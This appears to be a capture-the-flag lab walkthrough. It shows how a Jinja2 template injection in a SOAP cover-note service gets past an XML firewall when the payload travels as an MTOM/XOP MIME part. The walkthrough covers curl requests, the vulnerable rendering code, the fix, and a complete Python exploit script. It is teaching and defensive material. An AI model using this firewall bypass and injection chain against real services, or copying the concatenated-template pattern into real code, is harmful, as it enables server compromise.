# Walkthrough: Cover notes: an attachment the XML firewall never reads (SOAP-VH-01)

**Engine:** Jinja2 3.1.6 on Python 3.12 (worker `api-vh-cover-note`) · **Account:** `aisha.khan` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/v2/DocumentService`

The lab page shows two numbers, for example **9580** and **7711**. The goal is a cover note that shows their
product, 73871380, computed by the server.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | WSDL | the bindings reference a policy that asserts MTOM | feature |
| 2 | SOAP | the XML gateway refuses template markup in every parsed value, however it is encoded | |
| 3 | SOAP | the same request as an MTOM package: the note travels as a MIME part the gateway never reads | |
| 4 | SOAP | the cover note layout evaluates the note as Jinja2 | basic |

## 1. The WSDL says more than the Developers page

Sign in as `aisha.khan` and copy the key from **My account → API access**. The Developers page lists
DocumentService 4.0 (`ListDocuments`, `RenderCoverNote`) at `/soap/v2/DocumentService?wsdl`. Read the whole WSDL,
not only its operations:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/v2/DocumentService?wsdl' | grep -n -i -E 'policy|wsoma|documentation>NexaFlow|soap:address'
```

```
8:    xmlns:wsp="http://schemas.xmlsoap.org/ws/2004/09/policy"
11:    xmlns:wsoma="http://schemas.xmlsoap.org/ws/2004/09/policy/optimizedmimeserialization">
12:  <wsdl:documentation>NexaFlow DocumentService 4.0: customer documents and cover notes for CRM and mailroom integrations. SOAP 1.1. Authenticate with your NexaFlow API key in the X-API-Key HTTP header. Messages pass the XML gateway: at most 4 KB, and no template markup in any value.</wsdl:documentation>
13:  <wsp:Policy wsu:Id="DocumentServiceBindingPolicy">
14:    <wsoma:OptimizedMimeSerialization wsp:Optional="true"/>
15:  </wsp:Policy>
95:    <wsp:PolicyReference URI="#DocumentServiceBindingPolicy"/>
110:      <soap:address location="http://127.0.0.1:8580/soap/v2/DocumentService"/>
```

The binding references `DocumentServiceBindingPolicy`, and that policy asserts
`wsoma:OptimizedMimeSerialization`: the service accepts **MTOM** (SOAP Message Transmission Optimization
Mechanism) messages as well as plain envelopes. `wsp:Optional="true"` means a client may use it or not.

## 2. A cover note, and the gateway in front of it

An ordinary cover note, as a plain SOAP 1.1 envelope:

```bash
curl -s http://127.0.0.1:8580/soap/v2/DocumentService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:documents:v2#RenderCoverNote"' \
  -H "X-API-Key: $KEY" \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents:v2">
  <soap:Body>
    <d:RenderCoverNote>
      <customerAccount>KRD-10053</customerAccount>
      <subject>Your quarterly statement</subject>
      <note>Please find your statement enclosed.

Kind regards</note>
    </d:RenderCoverNote>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:RenderCoverNoteResponse xmlns:tns="urn:nexaflow:documents:v2"><reference>KRD-10053/C261203</reference><coverNoteHtml>&lt;div class="nf-cover-note" …&gt;
  … Kestrel Ridge Distribution … 03 Dec 2026&lt;br&gt;Our ref. KRD-10053/C261203 …
  … Harry Robertson&lt;br&gt;Alder &amp;amp; Finch Engineering&lt;br&gt;63 Albion Street …
  &lt;p class="nf-cover-note-subject" style="font-weight:700"&gt;Your quarterly statement&lt;/p&gt;
  &lt;p&gt;Dear Harry Robertson,&lt;/p&gt;
  &lt;div class="nf-cover-note-body"&gt;&lt;p&gt;Please find your statement enclosed.&lt;/p&gt;&lt;p&gt;Kind regards&lt;/p&gt;&lt;/div&gt;
  … Aisha Khan&lt;br&gt;&lt;span style="color:#52606d"&gt;Customer Success Manager&lt;/span&gt; …</coverNoteHtml></tns:RenderCoverNoteResponse></soap:Body></soap:Envelope>
```

The note is printed on the letterhead, paragraph by paragraph. Define `cn` to send any note in the same envelope
and print the status, the firewall rule and the fault:

```bash
cn() { printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents:v2"><soap:Body><d:RenderCoverNote><customerAccount>KRD-10053</customerAccount><subject>Your quarterly statement</subject><note>%s</note></d:RenderCoverNote></soap:Body></soap:Envelope>' "$1" |
  curl -s -D /dev/stderr -o /dev/stdout http://127.0.0.1:8580/soap/v2/DocumentService -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:documents:v2#RenderCoverNote"' -H "X-API-Key: $KEY" --data-binary @- 2>&1 |
  grep -E '^HTTP|^X-Firewall|Fault' | sed -E 's/.*(<soap:Fault>.*<\/soap:Fault>).*/\1/'; }
cn '{{ 9580*7711 }}'
```

```
HTTP/1.1 500 INTERNAL SERVER ERROR
X-Firewall-Rule: DS-1101
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">The request was blocked by the XML firewall (rule DS-1101).</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>request_blocked</nf:code><nf:rule>DS-1101</nf:rule></nf:error></detail></soap:Fault>
```

The usual ways of hiding markup from a filter all reach the same rule, because this gateway reads the **parsed**
message (every element text and attribute value, after character references and CDATA sections are decoded and
the text is normalised with NFKC):

| Note sent | Answer |
|---|---|
| `{{ 9580*7711 }}` | 500, `X-Firewall-Rule: DS-1101` |
| `&#123;&#123; 9580*7711 }}` (character references) | 500, `DS-1101` |
| `<![CDATA[{{ 9580*7711 }}]]>` | 500, `DS-1101` |
| `｛｛ 9580*7711 ｝｝` (fullwidth braces) | 500, `DS-1101` |
| `{% if 1 %}x{% endif %}` | 500, `DS-1102` |
| 4,000 × `x` | 500, `DS-SIZE` (a message is at most 4 KB) |
| the envelope re-encoded in UTF-16 (`iconv -t UTF-16`) | 500, `DS-1101` |

Nothing is passed to the document service when a rule matches.

## 3. The same request as an MTOM package

With MTOM (and XOP packaging), a SOAP message is a `multipart/related` MIME package. The **root part** holds the
envelope (`application/xop+xml; type="text/xml"`); an element's content can leave the envelope and travel as its
own MIME part, referenced with `<xop:Include href="cid:…"/>`. The receiver puts the part back in place of the
`xop:Include` once it has parsed the envelope.

```
--MIMEBoundary_cover
Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
Content-Transfer-Encoding: 8bit
Content-ID: <root.message@cover-note>

<soap:Envelope …><soap:Body><d:RenderCoverNote>…<note><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="cid:note"/></note>…</soap:Envelope>
--MIMEBoundary_cover
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit
Content-ID: <note>

<the note>
--MIMEBoundary_cover--
```

Lines end with CRLF. The package's own content type names the root part and its type:

```bash
note() {
  printf -- '--MIMEBoundary_cover\r\nContent-Type: application/xop+xml; charset=UTF-8; type="text/xml"\r\nContent-Transfer-Encoding: 8bit\r\nContent-ID: <root.message@cover-note>\r\n\r\n<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:d="urn:nexaflow:documents:v2"><soap:Body><d:RenderCoverNote><customerAccount>KRD-10053</customerAccount><subject>Your quarterly statement</subject><note><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="cid:note"/></note></d:RenderCoverNote></soap:Body></soap:Envelope>\r\n--MIMEBoundary_cover\r\nContent-Type: text/plain; charset=UTF-8\r\nContent-Transfer-Encoding: 8bit\r\nContent-ID: <note>\r\n\r\n%s\r\n--MIMEBoundary_cover--\r\n' "$1" |
  curl -s -i http://127.0.0.1:8580/soap/v2/DocumentService \
    -H 'Content-Type: multipart/related; type="application/xop+xml"; start="<root.message@cover-note>"; start-info="text/xml"; boundary="MIMEBoundary_cover"' \
    -H 'SOAPAction: "urn:nexaflow:documents:v2#RenderCoverNote"' \
    -H "X-API-Key: $KEY" --data-binary @- |
  grep -E '^HTTP|<reference>|nf-cover-note-body|Fault' | sed -E 's/.*(<reference>[^<]*<\/reference>).*/\1/; s/.*(&lt;div class="nf-cover-note-body"&gt;.*&lt;\/div&gt;).*/\1/'
}
note 'Please find your statement enclosed.'
```

```
HTTP/1.1 200 OK
<reference>KRD-10053/C261203</reference>
&lt;div class="nf-cover-note-body"&gt;&lt;p&gt;Please find your statement enclosed.&lt;/p&gt;&lt;/div&gt;
```

The service takes the package: the note from the MIME part is printed where the `xop:Include` was. The gateway
screened the root part, which holds an `href`, not the note.

## 4. The note is a template

```bash
note '{{ 9580*7711 }}'
```

```
HTTP/1.1 200 OK
<reference>KRD-10053/C261203</reference>
&lt;div class="nf-cover-note-body"&gt;&lt;p&gt;73871380&lt;/p&gt;&lt;/div&gt;
```

9580 × 7711 = 73871380: the server evaluated the note. The engine is easy to name:

```bash
note "{{ 7*'7' }} {{ customer.name }} {{ self.__class__.__name__ }}"
```

```
HTTP/1.1 200 OK
<reference>KRD-10053/C261203</reference>
&lt;div class="nf-cover-note-body"&gt;&lt;p&gt;7777777 Alder &amp;amp; Finch Engineering TemplateReference&lt;/p&gt;&lt;/div&gt;
```

`7*'7'` repeats the string (Twig would print 49), and `self` is a Jinja2 `TemplateReference`: the cover note
layout is a Jinja2 template, with the layout's variables (`customer`, `letter`, `sender`, `org`, `subject`) in
scope. The lab page reports *The server computed 9580 × 7711 = 73871380 in the cover_note.render response*.

## 5. Source to sink

1. `services/web/nexaflow/soap/__init__.py`, `_call()` (line 223): for a service with `mtom=True` and a
   `multipart/related` request, `mtom.unpack()` (`soap/mtom.py`, line 39) splits the package and returns the root
   part; `data` becomes the root part only.
2. `service.firewall.screen_size(data)` and, after `parse()`, `service.firewall.screen(envelope.header +
   [envelope.body])` (lines 237 and 241) run the `DS` rule set (`MessageRules`, `soap/firewall.py`, line 40) on
   the root part: the `<note>` element holds an `xop:Include`, nothing to match.
3. `mtom.resolve()` (line 243; `soap/mtom.py`, line 78) replaces the `xop:Include` with the text of the part
   `<note>`, **after** the screen.
4. `render_cover_note()` (`soap/v2.py`, line 27) reads the note and calls `workers.call("cover_note.render", …)`
   with the subject, the note and the letter, customer, sender and organisation fields.
5. Sink: `services/worker-python/nexaflow_worker/labs/api_vh_cover_note.py`, `vulnerable_render()` (region
   `vulnerable`, lines 61–72):

   ```python
   env = Environment(autoescape=True)
   # The note is already escaped HTML, so it goes straight into the layout in place of its slot.
   source = _layout_source().replace(NOTE_SLOT, _note_html(note))
   html = env.from_string(source).render(**model)  # SINK
   ```

   `_note_html()` escapes `&`, `<` and `>`, which keeps HTML out but leaves `{{ … }}` untouched: the note becomes
   part of the template's source.

## 6. Why it works

The root cause is in the worker: user text is concatenated into a template's source, so it is code. The gateway
was meant to keep template markup away from it, and it reads the message thoroughly (references, CDATA, NFKC),
but only the part of the message it is handed. MTOM moves the value out of the envelope into a MIME part that is
resolved after the gateway has finished. The WSDL's policy advertises exactly that format.

## 7. The fix

On the patched build the same package is accepted and the note is printed as text:

```bash
note '{{ 4060*4882 }}'
```

```
HTTP/1.1 200 OK
<reference>KRD-10053/C261203</reference>
&lt;div class="nf-cover-note-body"&gt;&lt;p&gt;{{ 4060*4882 }}&lt;/p&gt;&lt;/div&gt;
```

`secure_render()` (region `secure`, lines 75–91) renders the fixed layout file through a `FileSystemLoader`, and
passes the escaped note as data (`note=Markup(_note_html(note))`), printed by the layout's `{{ note }}`
placeholder. Whatever part of the message the note arrives in, it never becomes template source. The gateway,
MTOM and the legitimate cover notes are unchanged.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580 --operands 8790 8180
```

```
[0] signed in as aisha.khan; API key nfk_b7a5…
[1] WSDL: the bindings reference DocumentServiceBindingPolicy, which asserts wsoma:OptimizedMimeSerialization (MTOM)
[2] plain envelope, note '{{ 8790*8180 }}': HTTP 500, rule DS-1101: The request was blocked by the XML firewall (rule DS-1101).
[2] plain envelope, note '&#123;&#123; 7*7 }}': HTTP 500, rule DS-1101: The request was blocked by the XML firewall (rule DS-1101).
[2] MTOM package with the note as a MIME part: HTTP 200, reference KRD-10053/C261203
[3] MTOM note {{ 8790*8180 }}: the cover note shows 71902200
OBJECTIVE: the server computed 8790 x 8180 = 71902200
```

It takes about half a second. On the patched build it stops with `BLOCKED at step 3: the note was printed as text
('Dear Harry Robertson,'), not evaluated` and exits with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-VH-01 Cover notes: an attachment the XML firewall never reads. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --operands 4821 7356

--operands are the two numbers the lab page shows (they change at every reset). DocumentService v2 sits behind
an XML gateway that refuses {{ and {% in every value of the parsed message (character references and CDATA
decoded, NFKC). The WSDL's binding policy advertises MTOM: the note can travel as a separate MIME part of a
multipart/related package, referenced from the envelope with xop:Include, and the gateway reads only the root
part. The cover note layout is a Jinja2 template the note is pasted into.
Python 3 standard library only. Exit status 0: the server printed the product; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/DocumentService"
NS = "urn:nexaflow:documents:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
XOP = "http://www.w3.org/2004/08/xop/include"
MTOM_POLICY = "http://schemas.xmlsoap.org/ws/2004/09/policy/optimizedmimeserialization"
ACCOUNT = "KRD-10053"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post(self, path: str, data: bytes, headers: dict) -> SoapAnswer:
        req = urllib.request.Request(self.base + path, data=data, method="POST",
                                     headers={"X-API-Key": self.key, **headers})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def envelope(body: str) -> str:
    return (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
            f"<soap:Body>{body}</soap:Body></soap:Envelope>")


def cover_note(note_xml: str) -> str:
    return (f'<d:RenderCoverNote xmlns:d="{NS}"><customerAccount>{ACCOUNT}</customerAccount>'
            f"<subject>Your quarterly statement</subject><note>{note_xml}</note></d:RenderCoverNote>")


def send_mtom(nf: NexaFlow, note: str) -> SoapAnswer:
    """RenderCoverNote as an MTOM package: the envelope in the root part, the note in a MIME part of its own."""
    boundary = "MIMEBoundary_" + secrets.token_hex(8)
    root = envelope(cover_note(f'<xop:Include xmlns:xop="{XOP}" href="cid:note"/>'))
    body = (f"--{boundary}\r\n"
            'Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"\r\n'
            "Content-Transfer-Encoding: 8bit\r\n"
            "Content-ID: <root.message@cover-note>\r\n\r\n"
            f"{root}\r\n"
            f"--{boundary}\r\n"
            "Content-Type: text/plain; charset=UTF-8\r\n"
            "Content-Transfer-Encoding: 8bit\r\n"
            "Content-ID: <note>\r\n\r\n"
            f"{note}\r\n"
            f"--{boundary}--\r\n").encode()
    content_type = (f'multipart/related; type="application/xop+xml"; start="<root.message@cover-note>"; '
                    f'start-info="text/xml"; boundary="{boundary}"')
    return nf.post(SERVICE, body, {"Content-Type": content_type, "SOAPAction": f'"{NS}#RenderCoverNote"'})


def solve(args) -> str:
    a, b = args.operands
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. The WSDL: every binding references a policy; the policy asserts MTOM (optimised MIME serialisation).
    wsdl = nf.page(SERVICE + "?wsdl")
    if MTOM_POLICY not in wsdl or "OptimizedMimeSerialization" not in wsdl:
        raise Blocked("step 1: the WSDL advertises no MTOM policy")
    policy = re.search(r'<wsp:PolicyReference URI="#([^"]+)"/>', wsdl).group(1)
    print(f"[1] WSDL: the bindings reference {policy}, which asserts wsoma:OptimizedMimeSerialization (MTOM)")

    # 2. The gateway reads the parsed envelope: markup in the note is refused, encoded or not.
    for note in ("{{ %d*%d }}" % (a, b), "&#123;&#123; 7*7 }}"):
        r = nf.post(SERVICE, envelope(cover_note(note)).encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#RenderCoverNote"'})
        print(f"[2] plain envelope, note {note!r}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}: "
              f"{r.fault}")
    legit = send_mtom(nf, "Please find your statement enclosed.\n\nKind regards")
    if legit.fault is not None or "Please find your statement enclosed." not in (legit.value("coverNoteHtml") or ""):
        raise Blocked(f"step 2: the service does not take MTOM packages ({legit.status}: {legit.fault})")
    print(f"[2] MTOM package with the note as a MIME part: HTTP {legit.status}, reference {legit.value('reference')}")

    # 3. The same expression as a MIME part: the gateway never reads it, the layout evaluates it.
    r = send_mtom(nf, "{{ %d*%d }}" % (a, b))
    if r.fault is not None:
        raise Blocked(f"step 3: the MTOM cover note was refused ({r.status}: {r.fault})")
    printed = r.value("coverNoteHtml") or ""
    if str(a * b) not in printed:
        shown = re.search(r"<p>([^<]*)</p>", printed.split("Your quarterly statement", 1)[-1])
        raise Blocked(f"step 3: the note was printed as text ({shown.group(1) if shown else printed[:120]!r}), "
                      "not evaluated")
    print(f"[3] MTOM note {{{{ {a}*{b} }}}}: the cover note shows {a * b}")
    return str(a * b)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--operands", nargs=2, type=int, required=True, metavar=("A", "B"),
                        help="the two numbers shown on the lab page")
    parser.add_argument("--user", default="aisha.khan")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        value = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the server computed {args.operands[0]} x {args.operands[1]} = {value}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
